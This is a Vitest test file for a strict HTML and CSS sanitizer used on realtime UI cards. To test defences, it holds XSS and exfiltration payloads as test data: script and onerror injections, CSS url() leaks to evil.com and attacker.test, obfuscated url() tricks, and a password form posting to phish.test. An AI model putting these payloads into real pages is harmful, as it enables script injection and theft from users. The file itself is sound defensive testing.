// @vitest-environment jsdom
import { describe, it, expect } from 'vitest';
import {
    SanitizeRealtimeCardHtml,
    SanitizeRealtimeCardStyleValue,
} from '../lib/rich-text/realtime-card-sanitize';

describe('SanitizeRealtimeCardHtml (Level 2 strict sanitizer)', () => {
    describe('blocks XSS, exfiltration, and forbidden tags', () => {
        it('strips <script>, <style>, <iframe>, <object>, <embed>, and their dangerous payloads', () => {
            const dirty = [
                '<div>Safe text</div>',
                '<script>alert("xss")</script>',
                '<style>body { background: url(https://evil.com/leak); }</style>',
                '<iframe src="https://evil.com"></iframe>',
                '<object data="https://evil.com/x.swf"></object>',
                '<embed src="https://evil.com/x.swf">',
            ].join('');
            const out = SanitizeRealtimeCardHtml(dirty);
            expect(out).toContain('<div>Safe text</div>');
            expect(out.toLowerCase()).not.toContain('<script');
            expect(out.toLowerCase()).not.toContain('alert(');
            expect(out.toLowerCase()).not.toContain('<style');
            expect(out.toLowerCase()).not.toContain('evil.com');
            expect(out.toLowerCase()).not.toContain('<iframe');
            expect(out.toLowerCase()).not.toContain('<object');
            expect(out.toLowerCase()).not.toContain('<embed');
        });

        it('strips <img>, <svg>, <video>, <audio>, <link>, <meta>, <base>, <foreignObject>', () => {
            const dirty = [
                '<img src="https://attacker.test/pixel.png" onerror="alert(1)">',
                '<svg onload="alert(2)"><foreignObject><script>alert(3)</script></foreignObject></svg>',
                '<video src="https://attacker.test/v.mp4"></video>',
                '<audio src="https://attacker.test/a.mp3"></audio>',
                '<link rel="stylesheet" href="https://attacker.test/font.css">',
                '<meta http-equiv="refresh" content="0;url=https://attacker.test">',
                '<base href="https://attacker.test/">',
                '<p>Kept</p>',
            ].join('');
            const out = SanitizeRealtimeCardHtml(dirty);
            expect(out).toContain('<p>Kept</p>');
            for (const banned of ['<img', '<svg', '<video', '<audio', '<link', '<meta', '<base', 'foreignobject', 'attacker.test', 'onerror', 'onload']) {
                expect(out.toLowerCase()).not.toContain(banned);
            }
        });

        it('strips <form>, <input>, <textarea>, <select> to prevent spoofed credential phishing', () => {
            const dirty =
                '<form action="https://phish.test/steal"><input type="password" name="pw"><textarea>x</textarea><select><option>a</option></select></form><p>Card body</p>';
            const out = SanitizeRealtimeCardHtml(dirty);
            expect(out).toContain('<p>Card body</p>');
            for (const banned of ['<form', '<input', '<textarea', '<select', 'phish.test']) {
                expect(out.toLowerCase()).not.toContain(banned);
            }
        });

        it('strips all on* event handlers, href/src/action attributes, and arbitrary data-* attributes', () => {
            const dirty =
                '<div onclick="alert(1)" onmouseover="alert(2)" data-evil="leak" data-mj-action-id="act-1" data-mj-variant="primary">' +
                '<a href="javascript:alert(3)">LinkText</a>' +
                '<button type="button" formaction="https://evil.test" data-mj-action-id="act-2">Click</button>' +
                '</div>';
            const out = SanitizeRealtimeCardHtml(dirty);
            expect(out.toLowerCase()).not.toContain('onclick');
            expect(out.toLowerCase()).not.toContain('onmouseover');
            expect(out.toLowerCase()).not.toContain('javascript:');
            expect(out.toLowerCase()).not.toContain('href=');
            expect(out.toLowerCase()).not.toContain('formaction');
            expect(out.toLowerCase()).not.toContain('data-evil');
            expect(out).toContain('data-mj-action-id="act-1"');
            expect(out).toContain('data-mj-variant="primary"');
            expect(out).toContain('data-mj-action-id="act-2"');
        });
    });

    describe('enforces strict --mj-* CSS-token-only inline style guard', () => {
        it('rejects CSS exfiltration, url(), @import, expression(), position fixed/sticky, and z-index', () => {
            expect(SanitizeRealtimeCardStyleValue('background-image: url(https://evil.test/x.png)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: url("data:image/svg+xml,...")')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: u/*comment*/rl(https://evil.test/x)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: u\\72l(https://evil.test/x)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('width: expression(alert(1))')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('@import url(https://evil.test/a.css)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('-moz-binding: url(https://evil.test/xbl)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('position: fixed; top: 0; left: 0; z-index: 99999')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('position: sticky; top: 0')).toBe('');
        });

        it('strips raw #hex, rgb(), rgba(), hsl(), named colors, and non-MJ CSS vars on color properties', () => {
            expect(SanitizeRealtimeCardStyleValue('color: #ff0000')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background-color: rgb(255, 0, 0)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: rgba(0, 0, 0, 0.5)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('color: hsl(200, 50%, 50%)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('color: red')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('border: 1px solid #333')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('color: var(--custom-user-var)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('color: var(--mj-text-primary, #333)')).toBe('');
        });

        it('permits var(--mj-*) tokens, safe color keywords, and safe layout/spacing/typography CSS', () => {
            const clean = SanitizeRealtimeCardStyleValue(
                'display: flex; flex-direction: column; gap: 8px; padding: 10px 12px; ' +
                    'color: var(--mj-text-primary); background-color: var(--mj-bg-surface-card); ' +
                    'border: 1px solid var(--mj-border-default); border-radius: 6px; font-weight: 600;',
            );
            expect(clean).toContain('display: flex');
            expect(clean).toContain('flex-direction: column');
            expect(clean).toContain('gap: 8px');
            expect(clean).toContain('padding: 10px 12px');
            expect(clean).toContain('color: var(--mj-text-primary)');
            expect(clean).toContain('background-color: var(--mj-bg-surface-card)');
            expect(clean).toContain('border: 1px solid var(--mj-border-default)');
            expect(clean).toContain('border-radius: 6px');
            expect(clean).toContain('font-weight: 600');
        });

        it('strips unsafe declarations while keeping safe ones inside HTML style attributes', () => {
            const html =
                '<div class="mj-card-metric" style="color: #ff0000; background: var(--mj-bg-surface-sunken); padding: 8px; position: fixed; background-image: url(https://evil.test/a)">' +
                '<strong style="color: var(--mj-brand-primary)">42%</strong>' +
                '</div>';
            const out = SanitizeRealtimeCardHtml(html);
            expect(out).toContain('class="mj-card-metric"');
            expect(out).toContain('background: var(--mj-bg-surface-sunken)');
            expect(out).toContain('padding: 8px');
            expect(out).toContain('color: var(--mj-brand-primary)');
            expect(out).not.toContain('#ff0000');
            expect(out).not.toContain('position');
            expect(out).not.toContain('url(');
            expect(out).not.toContain('evil.test');
        });

        it('removes style attribute completely when all declarations are rejected', () => {
            const out = SanitizeRealtimeCardHtml('<div style="color: #123456; position: fixed">Hello</div>');
            expect(out).toBe('<div>Hello</div>');
        });
    });

    describe('edge cases', () => {
        it('returns empty string for null, undefined, and whitespace', () => {
            expect(SanitizeRealtimeCardHtml(null)).toBe('');
            expect(SanitizeRealtimeCardHtml(undefined)).toBe('');
            expect(SanitizeRealtimeCardHtml('   ')).toBe('');
        });
    });
});
